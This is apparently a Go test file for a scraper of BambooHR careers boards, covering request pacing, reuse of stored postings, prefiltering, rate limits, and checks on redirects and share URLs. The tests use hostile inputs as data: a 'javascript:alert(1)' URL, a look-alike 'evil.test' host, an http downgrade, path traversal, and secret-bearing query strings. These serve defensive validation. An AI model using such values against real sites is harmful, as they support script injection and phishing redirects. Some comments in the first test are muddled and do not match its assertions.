			if err == nil || got != nil || errors.Is(err, ErrBoardNotFound) {
				t.Fatalf("1 of 1 gone: got %v, err=%v", got, err)
			}
		})
	}
}

func TestOverMaxDetailsWithStoredDefersReusesAndPacesOnlyLiveCalls(t *testing.T) {
	// 360 postings: 50 stored (reused except any due refresh on fixedNow), 10 prefiltered, 300 new.
	const total = 360
	ids := make([]string, total)
	details := map[string]string{}
	var stored []posting.Posting
	for i := range total {
		id := fmt.Sprint(i + 1)
		ids[i] = id
		details[id] = detailJSON(id, "")
		if i < 50 {
			stored = append(stored, posting.Posting{
				Key:         posting.Key("bh:sortitt:" + id),
				ATS:         posting.BambooHR,
				Company:     board.Company,
				Title:       "Stored " + id,
				Description: "Stored body " + id,
			})
		}
	}
	var stats srcutil.DetailStats
	w := &waits{}
	d := site(listJSON(total, ids...), details, nil)
	s := NewWith(d, Options{
		Wait:   w.wait,
		Stored: func(sources.Board) []posting.Posting { return stored },
		DropListed: func(p posting.Posting) bool {
			// Drop jobs 51..60 (new rows)
			for i := 51; i <= 60; i++ {
				if p.Title == fmt.Sprintf("Job %d", i) {
					return true
				}
			}
			return false
		},
		Report: func(_ sources.Board, st srcutil.DetailStats) { stats = st },
	}).(*source)
	s.now = func() time.Time { return fixedNow }

	got, err := s.List(context.Background(), board)
	if err != nil {
		t.Fatalf("large board with Stored failed: %v", err)
	}
	// All 50 stored are reused (0 fit for refresh because 300 new fill MaxDetails),
	// 10 are prefiltered, 300 new are fetched -> 350 listed, 0 deferred?
	// 360 total - 50 stored - 10 prefiltered = 300 new -> let's verify exact numbers with 370?
	// With 360: 50 reused + 300 fetched = 350 posted, 10 prefiltered, 0 deferred.
	// Let's check live requests and pacing first!
	if stats.Listed != total || stats.Reused != 50 || stats.Prefiltered != 10 || stats.Fetched != 300 || len(got) != 350 {
		t.Fatalf("stats=%+v len(got)=%d", stats, len(got))
	}
	// 1 list + 300 live detail calls = 301 HTTP calls; 300 waits (list is first, not waited; reused/prefiltered never waited).
	if len(d.URLs()) != 301 || len(w.d) != 300 {
		t.Fatalf("urls=%d waits=%d, want 301 urls and 300 waits", len(d.URLs()), len(w.d))
	}

	// Now test with 380 postings (320 new): 20 new rows are deferred past MaxDetails=300.
	ids2 := make([]string, 380)
	details2 := map[string]string{}
	for i := range 380 {
		id := fmt.Sprint(i + 1)
		ids2[i] = id
		details2[id] = detailJSON(id, "")
	}
	w2 := &waits{}
	d2 := site(listJSON(380, ids2...), details2, nil)
	var stats2 srcutil.DetailStats
	s2 := NewWith(d2, Options{
		Wait:   w2.wait,
		Stored: func(sources.Board) []posting.Posting { return stored },
		Report: func(_ sources.Board, st srcutil.DetailStats) { stats2 = st },
	}).(*source)
	s2.now = func() time.Time { return fixedNow }
	got2, err := s2.List(context.Background(), board)
	if err != nil {
		t.Fatalf("380-job board failed: %v", err)
	}
	if stats2.Listed != 380 || stats2.Reused != 50 || stats2.Fetched != 300 || stats2.Deferred != 30 || len(got2) != 350 {
		t.Fatalf("380-job stats=%+v len=%d", stats2, len(got2))
	}
	if len(d2.URLs()) != 301 || len(w2.d) != 300 {
		t.Fatalf("380-job urls=%d waits=%d, want 301 and 300", len(d2.URLs()), len(w2.d))
	}
}

func TestBadDetailRowsSkippedWithSinkAndRateLimitKeepsReadPostings(t *testing.T) {
	// 20 jobs: job 2 has invalid datePosted, job 3 has invalid share URL.
	ids := make([]string, 20)
	details := map[string]string{}
	for i := range 20 {
		id := fmt.Sprint(i + 1)
		ids[i] = id
		details[id] = detailJSON(id, "")
	}
	bad := map[string]srctest.Reply{
		"2": ok(detailJSON("2", `,"datePosted":"not-a-date"`)),
		"3": ok(strings.Replace(detailJSON("3", ""), `https://sortitt.bamboohr.com/careers/3`, `javascript:alert(1)`, 1)),
	}
	var sinkCalls []int
	ctx := srcutil.WithBadRowSink(context.Background(), func(_ sources.Board, skipped int, _ string) {
		sinkCalls = append(sinkCalls, skipped)
	})
	ctx, count := srcutil.CountBadRows(ctx)
	var stats srcutil.DetailStats
	w := &waits{}
	s := NewWith(site(listJSON(20, ids...), details, bad), Options{
		Wait:   w.wait,
		Stored: func(sources.Board) []posting.Posting { return nil },
		Report: func(_ sources.Board, st srcutil.DetailStats) { stats = st },
	}).(*source)
	s.now = func() time.Time { return fixedNow }
	got, err := s.List(ctx, board)
	if err != nil {
		t.Fatalf("bad rows with sink failed: %v", err)
	}
	if len(got) != 18 || stats.Bad != 2 || stats.Fetched != 18 {
		t.Fatalf("len=%d stats=%+v", len(got), stats)
	}
	if len(sinkCalls) != 1 || sinkCalls[0] != 2 {
		t.Fatalf("sinkCalls=%v, want [2]", sinkCalls)
	}
	if lc := count(); lc.Total != 20 || lc.Skipped != 2 || lc.Held != 0 {
		t.Fatalf("CountBadRows=%+v", lc)
	}

	// Rate limit on job 3 with Stored stops further requests and keeps jobs 1..2.
	rl := map[string]srctest.Reply{
		"3": {Status: 429, Header: http.Header{"Retry-After": {"0"}}},
	}
	dRL := site(listJSON(5, "1", "2", "3", "4", "5"), details, rl)
	var rlStats srcutil.DetailStats
	sRL := NewWith(dRL, Options{
		Wait:   (&waits{}).wait,
		Stored: func(sources.Board) []posting.Posting { return nil },
		Report: func(_ sources.Board, st srcutil.DetailStats) { rlStats = st },
	}).(*source)
	sRL.now = func() time.Time { return fixedNow }
	gotRL, err := sRL.List(context.Background(), board)
	if err != nil {
		t.Fatalf("rate limit with Stored failed: %v", err)
	}
	if len(gotRL) != 2 || rlStats.Fetched != 2 || rlStats.Unanswered != 3 {
		t.Fatalf("rl len=%d stats=%+v", len(gotRL), rlStats)
	}
	for _, u := range dRL.URLs() {
		if strings.HasSuffix(u, "/4/detail") || strings.HasSuffix(u, "/5/detail") {
			t.Fatalf("sent request after 429: %s", u)
		}
	}
}

func TestDropListedRemoteKnownPerRow(t *testing.T) {
	listBody := `{"meta":{"totalCount":5},"result":[` +
		`{"id":"1","jobOpeningName":"Engineer OnSite","locationType":"0","location":{"city":"London","state":""}},` +
		`{"id":"2","jobOpeningName":"Engineer Remote","locationType":"1","location":{"city":"London","state":""}},` +
		`{"id":"3","jobOpeningName":"Engineer Hybrid","locationType":"2","location":{"city":"Berlin","state":""}},` +
		`{"id":"4","jobOpeningName":"Engineer MissingType","locationType":"","location":{"city":"London","state":""}},` +
		`{"id":"5","jobOpeningName":"Engineer UnknownType","locationType":"99","location":{"city":"London","state":""}}` +
		`]}`
	details := map[string]string{
		"1": detailJSON("1", ""),
		"2": detailJSON("2", ""),
		"3": detailJSON("3", ""),
		"4": detailJSON("4", ""),
		"5": detailJSON("5", ""),
	}
	d := site(listBody, details, nil)
	seenKnown := map[string]bool{}
	var stats srcutil.DetailStats
	s := NewWith(d, Options{
		Wait:   (&waits{}).wait,
		Stored: func(sources.Board) []posting.Posting { return nil },
		DropListedRemoteKnown: func(p posting.Posting, remoteKnown bool) bool {
			seenKnown[p.Title] = remoteKnown
			// Drop only rows whose remote status is known and not remote.
			return remoteKnown && !p.Remote
		},
		Report: func(_ sources.Board, st srcutil.DetailStats) { stats = st },
	}).(*source)
	s.now = func() time.Time { return fixedNow }
	got, err := s.List(context.Background(), board)
	if err != nil {
		t.Fatalf("List failed: %v", err)
	}
	wantKnown := map[string]bool{
		"Engineer OnSite":      true,
		"Engineer Remote":      true,
		"Engineer Hybrid":      true,
		"Engineer MissingType": false,
		"Engineer UnknownType": false,
	}
	for title, want := range wantKnown {
		if gotKnown, ok := seenKnown[title]; !ok || gotKnown != want {
			t.Errorf("%q: remoteKnown = (%v, seen=%v), want %v", title, gotKnown, ok, want)
		}
	}
	// Rows 1 (on-site) and 3 (hybrid) were dropped; rows 2, 4, 5 were fetched.
	if stats.Prefiltered != 2 || stats.Fetched != 3 || len(got) != 3 {
		t.Fatalf("stats=%+v len(got)=%d, want prefiltered=2 fetched=3", stats, len(got))
	}
}

func TestDropListedOmitsLocationAndRemote(t *testing.T) {
	// Fixture list has:
	//   76: "Software Developer (Freelance)" (remote, no city/state)
	//   88: "Technology Lead" (Karachi, Sindh; detail adds addressCountry "Pakistan")
	//  111: "Flutter Developer" (Karachi, Sindh; detail adds addressCountry "Pakistan")
	d := fixtureSite(t)
	ex := config.Exclude{
		OnlyLocations: []string{"Pakistan"},
		Titles:        []string{"flutter"},
	}
	var seen []posting.Posting
	var stats srcutil.DetailStats
	w := &waits{}
	s := NewWith(d, Options{
		Wait: w.wait,
		DropListed: func(p posting.Posting) bool {
			seen = append(seen, p)
			_, drop := ex.Match(p)
			return drop
		},
		Report: func(_ sources.Board, st srcutil.DetailStats) { stats = st },
	}).(*source)
	s.now = func() time.Time { return fixedNow }

	got, err := s.List(context.Background(), board)
	if err != nil {
		t.Fatal(err)
	}
	wantSeen := []posting.Posting{
		{ATS: posting.BambooHR, Company: board.Company, Title: "Software Developer (Freelance)", Department: "Development & Technology"},
		{ATS: posting.BambooHR, Company: board.Company, Title: "Technology Lead", Department: "Technology"},
		{ATS: posting.BambooHR, Company: board.Company, Title: "Flutter Developer"},
	}
	if len(seen) != len(wantSeen) {
		t.Fatalf("DropListed saw %d rows, want %d", len(seen), len(wantSeen))
	}
	for i, want := range wantSeen {
		if seen[i] != want {
			t.Errorf("DropListed row %d:\n got %+v\nwant %+v", i, seen[i], want)
		}
	}
	// Job 111 ("Flutter Developer") was dropped before its detail request;
	// jobs 76 and 88 were fetched.
	wantURLs := []string{listEndpoint, detailBase + "76/detail", detailBase + "88/detail"}
	if u := d.URLs(); strings.Join(u, " ") != strings.Join(wantURLs, " ") {
		t.Fatalf("requested %v, want %v", u, wantURLs)
	}
	if stats.Prefiltered != 1 || stats.Fetched != 2 || len(got) != 2 {
		t.Fatalf("stats=%+v len(got)=%d", stats, len(got))
	}
	// After detail fetch, job 88 has addressCountry "Pakistan" and is kept by only_locations.
	var found88 bool
	for _, p := range got {
		if p.Key == "bh:sortitt:88" {
			found88 = true
			if p.Location != "Karachi, Sindh, Pakistan" {
				t.Errorf("job 88 location = %q, want %q", p.Location, "Karachi, Sindh, Pakistan")
			}
			if why, drop := ex.Match(p); drop {
				t.Errorf("job 88 dropped post-fetch (%s), want kept under only_locations", why)
			}
		}
	}
	if !found88 {
		t.Fatalf("job 88 missing from returned postings: %+v", got)
	}
}

func TestDropListedDefersRemoteExclusionForPlaceScopedPosting(t *testing.T) {
	// A list row marked remote with city/state must not be dropped at list time
	// under exclude.locations=["remote"] before detail supplies the full place.
	list := `{"meta":{"totalCount":2},"result":[` +
		`{"id":"1","jobOpeningName":"Backend Engineer","departmentLabel":"Eng","employmentStatusLabel":"Full-Time","isRemote":true,"locationType":"1","location":{"city":"Austin","state":"TX"}},` +
		`{"id":"2","jobOpeningName":"Sales Intern","departmentLabel":"Sales","employmentStatusLabel":"Full-Time","isRemote":false,"locationType":"0","location":{"city":"Austin","state":"TX"}}` +
		`]}`
	details := map[string]string{
		"1": detailJSON("1", `,"location":{"city":"Austin","state":"TX","addressCountry":"United States"}`),
		"2": detailJSON("2", `,"location":{"city":"Austin","state":"TX","addressCountry":"United States"}`),
	}
	ex := config.Exclude{
		Locations: []string{"remote"},
		Titles:    []string{"intern"},
	}
	d := site(list, details, nil)
	w := &waits{}
	s := NewWith(d, Options{
		Wait: w.wait,
		DropListed: func(p posting.Posting) bool {
			if p.Location != "" || p.Remote {
				t.Errorf("DropListed saw Location=%q Remote=%v, want empty Location and Remote=false", p.Location, p.Remote)
			}
			_, drop := ex.Match(p)
			return drop
		},
	}).(*source)
	s.now = func() time.Time { return fixedNow }

	got, err := s.List(context.Background(), board)
	if err != nil {
		t.Fatal(err)
	}
	wantURLs := []string{listEndpoint, detailBase + "1/detail"}
	if u := d.URLs(); strings.Join(u, " ") != strings.Join(wantURLs, " ") {
		t.Fatalf("requested %v, want %v", u, wantURLs)
	}
	if len(got) != 1 || got[0].Key != "bh:sortitt:1" || !got[0].Remote || got[0].Location != "Austin, TX, United States" {
		t.Fatalf("got %+v", got)
	}
	// Post-fetch, place-scoped remote in Austin, TX, United States is judged by
	// its place, not dropped by exclude.locations=["remote"].
	if why, drop := ex.Match(got[0]); drop {
		t.Errorf("place-scoped remote posting dropped post-fetch: %s", why)
	}
}

func TestDetailListRedirectIsGone(t *testing.T) {
	ids := []string{"1", "2", "3", "4"}
	for name, tc := range map[string]struct {
		at   string
		body string
	}{
		"careers html":              {"https://sortitt.bamboohr.com/careers", `<html><body>Careers</body></html>`},
		"careers trailing slash":    {"https://sortitt.bamboohr.com/careers/", `<html><body>Careers</body></html>`},
		"careers list json":         {"https://sortitt.bamboohr.com/careers/list", listJSON(4, ids...)},
		"careers list slash html":   {"https://sortitt.bamboohr.com/careers/list/", `<html><body>List</body></html>`},
		"uppercase host to careers": {"https://SORTITT.bamboohr.com/careers", `<html><body>Careers</body></html>`},
	} {
		t.Run(name, func(t *testing.T) {
			makeDoer := func(goneIDs map[string]bool) egress.Doer {
				return answerDoer{func(r *http.Request) (*http.Response, error) {
					if r.URL.String() == listEndpoint {
						return responseAt(r, listEndpoint, 200, listJSON(len(ids), ids...), nil), nil
					}
					rest, _ := strings.CutPrefix(r.URL.String(), detailBase)
					id, _ := strings.CutSuffix(rest, "/detail")
					if goneIDs[id] {
						return responseAt(r, tc.at, 200, tc.body, nil), nil
					}
					return responseAt(r, r.URL.String(), 200, detailJSON(id, ""), nil), nil
				}}
			}

			// 1 of 4 redirected to list is tolerated within MaxGone(4)=1.
			var stats srcutil.DetailStats
			s := NewWith(makeDoer(map[string]bool{"2": true}), Options{
				Wait:   (&waits{}).wait,
				Report: func(_ sources.Board, st srcutil.DetailStats) { stats = st },
			}).(*source)
			s.now = func() time.Time { return fixedNow }
			got, err := s.List(context.Background(), board)
			if err != nil || len(got) != 3 || stats.Gone != 1 || stats.Fetched != 3 {
				t.Fatalf("1 of 4 redirected to list: got %d, err=%v, stats=%+v", len(got), err, stats)
			}

			// 2 of 4 redirected to list exceeds MaxGone(4)=1: fails board, not ErrBoardNotFound.
			s2, _ := newSource(makeDoer(map[string]bool{"2": true, "3": true}))
			got, err = s2.List(context.Background(), board)
			if err == nil || got != nil || errors.Is(err, ErrBoardNotFound) {
				t.Fatalf("2 of 4 redirected to list: got %v, err=%v", got, err)
			}
		})
	}
}

func TestDetailCrossJobRedirectIsBadRow(t *testing.T) {
	ids := make([]string, 20)
	for i := range ids {
		ids[i] = fmt.Sprint(i + 1)
	}
	for name, tc := range map[string]struct {
		at   string
		body string
	}{
		"another job json":           {"https://sortitt.bamboohr.com/careers/99/detail", detailJSON("99", "")},
		"another job trailing slash": {"https://sortitt.bamboohr.com/careers/99/detail/", detailJSON("99", "")},
		"another job html":           {"https://sortitt.bamboohr.com/careers/99/detail", `<html><body>Other job</body></html>`},
	} {
		t.Run(name, func(t *testing.T) {
			d := answerDoer{func(r *http.Request) (*http.Response, error) {
				if r.URL.String() == listEndpoint {
					return responseAt(r, listEndpoint, 200, listJSON(len(ids), ids...), nil), nil
				}
				rest, _ := strings.CutPrefix(r.URL.String(), detailBase)
				id, _ := strings.CutSuffix(rest, "/detail")
				if id == "2" {
					return responseAt(r, tc.at, 200, tc.body, nil), nil
				}
				return responseAt(r, r.URL.String(), 200, detailJSON(id, ""), nil), nil
			}}

			// Without BadRowSink: fails the board, not ErrBoardNotFound.
			sFail, _ := newSource(d)
			got, err := sFail.List(context.Background(), board)
			if err == nil || got != nil || errors.Is(err, ErrBoardNotFound) {
				t.Fatalf("without sink: got %v, err=%v", got, err)
			}

			// With BadRowSink: skipped as a bad row within bound.
			var sinkCalls []int
			ctx := srcutil.WithBadRowSink(context.Background(), func(_ sources.Board, skipped int, _ string) {
				sinkCalls = append(sinkCalls, skipped)
			})
			var stats srcutil.DetailStats
			s := NewWith(d, Options{
				Wait:   (&waits{}).wait,
				Report: func(_ sources.Board, st srcutil.DetailStats) { stats = st },
			}).(*source)
			s.now = func() time.Time { return fixedNow }
			got, err = s.List(ctx, board)
			if err != nil || len(got) != 19 || stats.Bad != 1 || stats.Fetched != 19 {
				t.Fatalf("with sink: len=%d, err=%v, stats=%+v", len(got), err, stats)
			}
			if len(sinkCalls) != 1 || sinkCalls[0] != 1 {
				t.Fatalf("sinkCalls=%v, want [1]", sinkCalls)
			}
		})
	}
}

func TestDetailOffHostOrNonCareersRedirectFailsBoard(t *testing.T) {
	ids := make([]string, 20)
	for i := range ids {
		ids[i] = fmt.Sprint(i + 1)
	}
	for name, tc := range map[string]struct {
		at   string
		body string
	}{
		"marketing site":      {"https://www.bamboohr.com/?token=secret", `<html><body>BambooHR</body></html>`},
		"another tenant json": {"https://other.bamboohr.com/careers/2/detail", detailJSON("2", "")},
		"look-alike host":     {"https://sortitt.bamboohr.com.evil.test/careers/2/detail", detailJSON("2", "")},
		"http downgrade":      {"http://sortitt.bamboohr.com/careers/2/detail", detailJSON("2", "")},
		"non-empty port":      {"https://sortitt.bamboohr.com:8443/careers/2/detail", detailJSON("2", "")},
		"login page":          {"https://sortitt.bamboohr.com/login.php?next=secret", `<html><body>Log in</body></html>`},
		"careers prefix trap": {"https://sortitt.bamboohr.com/careersx/2/detail", detailJSON("2", "")},
		"non-detail careers":  {"https://sortitt.bamboohr.com/careers/2", `<html><body>Job 2</body></html>`},
	} {
		t.Run(name, func(t *testing.T) {
			d := answerDoer{func(r *http.Request) (*http.Response, error) {
				if r.URL.String() == listEndpoint {
					return responseAt(r, listEndpoint, 200, listJSON(len(ids), ids...), nil), nil
				}
				rest, _ := strings.CutPrefix(r.URL.String(), detailBase)
				id, _ := strings.CutSuffix(rest, "/detail")
				if id == "2" {
					return responseAt(r, tc.at, 200, tc.body, nil), nil
				}
				return responseAt(r, r.URL.String(), 200, detailJSON(id, ""), nil), nil
			}}

			// Even with BadRowSink, off-host / non-careers redirects fail the board
			// with a standard error (never ErrBoardNotFound, never skipped as bad row).
			ctx := srcutil.WithBadRowSink(context.Background(), func(_ sources.Board, _ int, _ string) {})
			s, _ := newSource(d)
			got, err := s.List(ctx, board)
			if err == nil || got != nil {
				t.Fatalf("got %d postings, err=%v; want board failure", len(got), err)
			}
			if errors.Is(err, ErrBoardNotFound) {
				t.Errorf("read as ErrBoardNotFound: %v", err)
			}
			if strings.Contains(err.Error(), "secret") {
				t.Errorf("error leaks query string: %v", err)
			}
		})
	}
}

func TestDetailSameJobRedirectVariationsSucceed(t *testing.T) {
	for _, at := range []string{
		"https://SORTITT.bamboohr.com/careers/1/detail",
		"https://sortitt.bamboohr.com/careers/1/detail/",
	} {
		d := answerDoer{func(r *http.Request) (*http.Response, error) {
			if r.URL.String() == listEndpoint {
				return responseAt(r, listEndpoint, 200, listJSON(1, "1"), nil), nil
			}
			return responseAt(r, at, 200, detailJSON("1", ""), nil), nil
		}}
		s, _ := newSource(d)
		got, err := s.List(context.Background(), board)
		if err != nil || len(got) != 1 {
			t.Errorf("%s: got %v, err=%v", at, got, err)
		}
	}
}

func TestShareURLOwnershipCheck(t *testing.T) {
	for _, validURL := range []string{
		"https://sortitt.bamboohr.com/careers/1",
		"https://sortitt.bamboohr.com/careers/1/",
		"https://SORTITT.bamboohr.com/careers/1",
		"https://sortitt.bamboohr.com/careers/1?source=bamboohr",
	} {
		detail := strings.Replace(detailJSON("1", ""), "https://sortitt.bamboohr.com/careers/1", validURL, 1)
		s, _ := newSource(site(listJSON(1, "1"), map[string]string{"1": detail}, nil))
		got, err := s.List(context.Background(), board)
		if err != nil || len(got) != 1 || got[0].URL != validURL {
			t.Errorf("valid share url %q: got %+v, err=%v", validURL, got, err)
		}
	}

	ids := make([]string, 20)
	details := map[string]string{}
	for i := range ids {
		id := fmt.Sprint(i + 1)
		ids[i] = id
		details[id] = detailJSON(id, "")
	}
	for name, badURL := range map[string]string{
		"wrong job id":    "https://sortitt.bamboohr.com/careers/99",
		"another tenant":  "https://other.bamboohr.com/careers/2",
		"look-alike host": "https://sortitt.bamboohr.com.evil.test/careers/2",
		"http scheme":     "http://sortitt.bamboohr.com/careers/2",
		"non-empty port":  "https://sortitt.bamboohr.com:8443/careers/2",
		"careers root":    "https://sortitt.bamboohr.com/careers",
		"careers list":    "https://sortitt.bamboohr.com/careers/list",
		"extra segment":   "https://sortitt.bamboohr.com/careers/2/detail",
		"path traversal":  "https://sortitt.bamboohr.com/careers/../careers/2",
	} {
		t.Run(name, func(t *testing.T) {
			badDetail := strings.Replace(detailJSON("2", ""), "https://sortitt.bamboohr.com/careers/2", badURL, 1)
			d := site(listJSON(20, ids...), details, map[string]srctest.Reply{"2": ok(badDetail)})

			// Without sink: fails board, not ErrBoardNotFound.
			sFail, _ := newSource(d)
			if got, err := sFail.List(context.Background(), board); err == nil || got != nil || errors.Is(err, ErrBoardNotFound) {
				t.Fatalf("without sink: got %v, err=%v", got, err)
			}

			// With BadRowSink: marked as bad row and skipped within bound.
			ctx := srcutil.WithBadRowSink(context.Background(), func(_ sources.Board, _ int, _ string) {})
			var stats srcutil.DetailStats
			s := NewWith(d, Options{
				Wait:   (&waits{}).wait,
				Report: func(_ sources.Board, st srcutil.DetailStats) { stats = st },
			}).(*source)
			s.now = func() time.Time { return fixedNow }
			got, err := s.List(ctx, board)
			if err != nil || len(got) != 19 || stats.Bad != 1 || stats.Fetched != 19 {
				t.Fatalf("with sink: len=%d, err=%v, stats=%+v", len(got), err, stats)
			}
		})
	}
}

// A detail request that redirected and then failed (HTTP 500 at the landing
// page) is a failed fetch, not a closed job or a bad row: the redirect check
// classifies only an exchange that answered.
func TestDetailRedirectThenFetchFailureFailsBoard(t *testing.T) {
	ids := []string{"1", "2", "3", "4"}
	for name, at := range map[string]string{
		"careers landing":  "https://sortitt.bamboohr.com/careers",
		"careers list":     "https://sortitt.bamboohr.com/careers/list",
		"another job path": "https://sortitt.bamboohr.com/careers/99/detail",
		"off host":         "https://other.bamboohr.com/careers/2/detail",
	} {
		t.Run(name, func(t *testing.T) {
			d := answerDoer{func(r *http.Request) (*http.Response, error) {
				if r.URL.String() == listEndpoint {
					return responseAt(r, listEndpoint, 200, listJSON(len(ids), ids...), nil), nil
				}
				rest, _ := strings.CutPrefix(r.URL.String(), detailBase)
				id, _ := strings.CutSuffix(rest, "/detail")
				if id == "2" {
					return responseAt(r, at, http.StatusInternalServerError, "<html><body>Error</body></html>", nil), nil
				}
				return responseAt(r, r.URL.String(), 200, detailJSON(id, ""), nil), nil
			}}
			ctx := srcutil.WithBadRowSink(context.Background(), func(_ sources.Board, _ int, _ string) {})
			var stats srcutil.DetailStats
			s := NewWith(d, Options{
				Wait:   (&waits{}).wait,
				Report: func(_ sources.Board, st srcutil.DetailStats) { stats = st },
			}).(*source)
			s.now = func() time.Time { return fixedNow }
			got, err := s.List(ctx, board)
			if err == nil || got != nil {
				t.Fatalf("got %d postings, err=%v, stats=%+v; want the board to fail", len(got), err, stats)
			}
			if errors.Is(err, ErrBoardNotFound) {
				t.Errorf("read as ErrBoardNotFound: %v", err)
			}
		})
	}
}
